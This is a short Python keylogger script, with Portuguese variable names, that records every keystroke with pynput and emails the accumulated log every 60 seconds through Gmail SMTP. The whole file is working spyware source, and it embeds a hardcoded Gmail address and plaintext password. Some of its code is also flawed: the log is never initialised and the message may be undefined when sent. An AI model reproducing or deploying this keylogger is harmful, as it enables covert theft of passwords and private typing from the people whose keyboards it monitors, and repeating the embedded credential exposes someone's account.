from pynput import keyboard
import smtplib
from email.mime.text import MIMEText
from threading import Timer

email_origem="warvidagroot@gmail.com"
Email_destino="warvidagroot@gmail.com"
senha="pato4114@@"

def enviar_email():
    global log
    if log:
        msg = MIMEText(log)
        msg['Subject'] = 'Keylogger Log'
        msg['From'] = email_origem
        msg['To'] = Email_destino
    try: 
        server = smtplib.SMTP('smtp.gmail.com', 587)
        server.starttls()
        server.login(email_origem, senha)
        server.send_message(msg)
        server.quit()
    except Exception as e:
        print("Erro ao enviar email", e)
    log = ""

    Timer(60, enviar_email).start()

def on_press(key):
    global log
    try:
        log += key.char
    except AttributeError:
        if key == keyboard.Key.space:
            log += " "
        elif key == keyboard.Key.enter:
            log += "\n"
        elif key == keyboard.Key.tab:
            log += "\t"
        elif key == keyboard.Key.backspace:
            log += " "
        elif key == keyboard.Key.esc:
            log += "[ESC]"
        elif key == keyboard.Key.delete:
            log += "[DEL]"
        else:
            log += f"[{key}]"
with keyboard.Listener(on_press=on_press) as listener:
    listener.join()
    enviar_email()